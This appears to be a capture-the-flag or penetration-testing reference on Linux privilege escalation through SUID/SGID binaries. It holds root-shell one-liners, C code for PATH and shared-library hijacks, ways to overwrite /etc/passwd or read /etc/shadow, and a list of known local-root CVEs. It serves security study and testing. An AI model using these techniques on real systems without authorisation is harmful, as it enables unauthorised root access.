# SUID / SGID

Set-user-ID (SUID, mode `4000`) makes a program run with the effective UID of its owner instead of the caller. If the owner is `root`, the program runs as root even when launched by a normal user. Set-group-ID (SGID, mode `2000`) does the same for the group. On directories, SGID makes new files inherit the directory's group.

SUID/SGID is only useful if the binary does something you can abuse: spawn a shell, read/write a file, run a command with a controllable path/argument, or load a library from a writable location.

## Enumerate

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
find / -perm /6000 -type f 2>/dev/null
find / -perm -4000 -ls 2>/dev/null
find / -perm -2000 -type d 2>/dev/null
```

List ownership and permissions for each result:

```bash
find / -perm -4000 -type f -printf '%u:%g %m %p\n' 2>/dev/null
```

Quick static check for interesting custom binaries:

```bash
for b in $(find / -perm -4000 -type f 2>/dev/null); do
  echo "=== $b"
  file "$b"
  strings "$b" 2>/dev/null | grep -E '/bin|system|popen|exec|cat |flag' | head
done
```

Compare the list against a clean install: standard SUID binaries (`su`, `passwd`, `mount`, `umount`, `pkexec`, `sudo`, `chsh`, `newgrp`) may be normal, while an unexpected custom binary in `/usr/local/bin` or `/opt` is a strong lead.

## GTFOBins Quick Reference

Look up the exact binary on [GTFOBins](https://gtfobins.github.io/) under the **SUID** section; not every binary preserves effective root, and some need a specific invocation or setuid call.

Examples when the matching binary is SUID:

```bash
# Shell itself
./bash -p

# find
./find . -exec /bin/sh -p \; -quit

# Python
./python3 -c 'import os; os.setuid(0); os.setgid(0); os.system("/bin/sh")'

# Perl
./perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/sh";'

# awk
./awk 'BEGIN {system("/bin/sh")}'

# vim
./vim -c ':!/bin/sh'

# tar checkpoint action
./tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

If a spawned shell drops privileges back to your normal user, use the interpreter to call `setuid(0)`/`setgid(0)` before spawning, or invoke a shell with `-p` so it preserves effective IDs.

Other GTFOBins patterns to look for:

```text
editors/pagers: vim, nano, less, more, man
interpreters: python, perl, ruby, php, lua, node, awk
file tools: tar, zip, cp, rsync, find, sed
network/tools: nmap (legacy interactive mode), git, env, busybox
```

If a SUID binary like `cp` or `mv` can write arbitrary files as root, use it to replace `/etc/passwd` with a version containing a uid 0 account, or overwrite a root script you know will execute.

## Custom SUID Binary Analysis

Start with basic triage:

```bash
file /usr/local/bin/target
checksec --file=/usr/local/bin/target 2>/dev/null
ltrace /usr/local/bin/target 2>/dev/null
strace -f /usr/local/bin/target 2>/dev/null
```

Disassemble or inspect strings to find the sink:

```bash
objdump -d -M intel /usr/local/bin/target | less
strings -a /usr/local/bin/target | less
```

Look for:

```text
system(), popen(), execve(), execl(), fork()
relative command names such as "date", "cat", "ls"
open()/fopen()/fread()/fwrite() on user-controlled paths
strcpy(), sprintf(), gets(), scanf() without bounds checks
dlopen() or linked libraries loaded from a writable directory
```

### PATH Hijack

If a SUID binary executes a command by relative name (for example `system("date")` or `popen("cat /some/file")`), it searches `PATH`. If a writable directory appears in PATH before the real command, put a malicious binary there:

```bash
mkdir -p /tmp/hijack
cat > /tmp/hijack/date.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
int main(void) {
    setuid(0);
    setgid(0);
    system("/bin/sh -p");
    return 0;
}
EOF
gcc /tmp/hijack/date.c -o /tmp/hijack/date
chmod +x /tmp/hijack/date
export PATH=/tmp/hijack:$PATH
/usr/local/bin/target
```

A shell script can also work:

```bash
cat > /tmp/hijack/date <<'EOF'
#!/bin/sh
/bin/sh -p
EOF
chmod +x /tmp/hijack/date
```

The writable directory must be in the PATH used by the SUID binary; if `/tmp` is not included, look for a writable directory that is, or check whether the binary uses a relative path from the current directory.

### Shared Library Hijack

Check linked libraries and runtime search paths:

```bash
ldd /usr/local/bin/target
readelf -d /usr/local/bin/target | grep -E 'RPATH|RUNPATH|NEEDED'
strace -e trace=openat /usr/local/bin/target 2>&1 | grep '\.so'
```

If the binary loads a `.so` from a writable directory (for example an `$ORIGIN` RUNPATH or `dlopen("./lib.so")`), compile a malicious library:

```c
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor)) void init(void) {
    setuid(0);
    setgid(0);
    system("/bin/sh -p");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /writable/path/libmissing.so /tmp/evil.c
/usr/local/bin/target
```

Important: for a genuinely SUID binary, glibc runs in secure-execution mode (`AT_SECURE`) and ignores `LD_PRELOAD`, `LD_LIBRARY_PATH`, and `LD_AUDIT`. Only a writable RPATH/RUNPATH, an explicit `dlopen()` path, or a library in a writable system directory will work. `LD_PRELOAD` is useful for sudo entries with `env_keep`, not normal SUID binaries.

### File Read, Write, And Argument Bugs

A SUID binary may expose a privileged file operation directly:

```text
reads a filename from argv and opens it as root -> read /etc/shadow or /root/flag
writes user input to a path -> overwrite /etc/passwd, /etc/ld.so.preload, or root scripts
runs a command with user-controlled argument -> option injection or command injection
copies a file while preserving permissions -> copy /bin/bash, chmod +s it
```

When testing file writes, back up the target or use a challenge container; overwriting system files can break your shell.

### Memory Corruption

If the custom SUID binary has an obvious overflow (`gets`, unchecked `strcpy`, format string), treat it like a local pwn challenge: find the offset, check protections (`checksec`), and use `ret2win`/`ret2libc`/`one_gadget` with the local binary. The binary runs as root, so a shell from the exploit is root.

## SGID Specifics

```bash
find / -perm -2000 -type f 2>/dev/null
find / -perm -2000 -type d 2>/dev/null
```

An SGID binary runs with the file's group ID. Check the group owner:

```bash
find / -perm -2000 -type f -printf '%u:%g %m %p\n' 2>/dev/null
```

Interesting cases:

- Group is `shadow`: can read `/etc/shadow` if the binary lets you read arbitrary files or execute a shell that preserves the egid.
- Group is `disk`: can access raw block devices, potentially editing the filesystem directly.
- Group is `adm`: can read protected logs.
- Group is `docker`: access to the Docker daemon socket, effectively root (see `container-escape.md`).
- Custom SGID binary reads a file path you supply -> point it at `/etc/shadow` or group-protected flags.

SGID directories make new files inherit the group; combine with group-writable service directories or scripts executed by that group.

## Known Vulnerable SUID Binaries

Check versions before using public exploits:

```bash
ls -l /usr/bin/pkexec /usr/bin/sudo 2>/dev/null
pkexec --version 2>/dev/null
sudo -V 2>/dev/null
```

Common examples:

```text
CVE-2021-4034  PwnKit      pkexec local root (most distros with unpatched polkit)
CVE-2021-3156  Baron Samedit  sudo heap overflow (version-dependent)
CVE-2019-14287 sudo -u#-1 bypass with (ALL, !root) sudoers rules
```

For any other unusual SUID/SGID binary, check its version, the distribution package, and `searchsploit` for matching local exploits.

## Checklist

1. Run both SUID and SGID `find` commands and list owner/group/permissions.
2. Match standard binaries against GTFOBins and test the SUID payload.
3. Inspect unexpected custom binaries with `file`, `strings`, `ltrace`, `strace`, and `objdump`.
4. Test PATH hijacking for relative command execution and shared-library hijacking for writable RPATH/dlopen.
5. Try direct privileged file read/write bugs and argument/option injection.
6. Check SGID group powers (`shadow`, `disk`, `adm`, `docker`) and SGID directories.
7. Check `pkexec`/`sudo` versions for known local root CVEs.

## References

- [GTFOBins](https://gtfobins.github.io/)
- [HackTricks: SUID / SGID Executables](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#suid-sgid-capabilities)
- [PayloadsAllTheThings: Linux Privilege Escalation](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Linux%20Privilege%20Escalation)
- [PwnKit (CVE-2021-4034)](https://github.com/berdav/CVE-2021-4034)
- [Baron Samedit (CVE-2021-3156)](https://github.com/blasty/CVE-2021-3156)
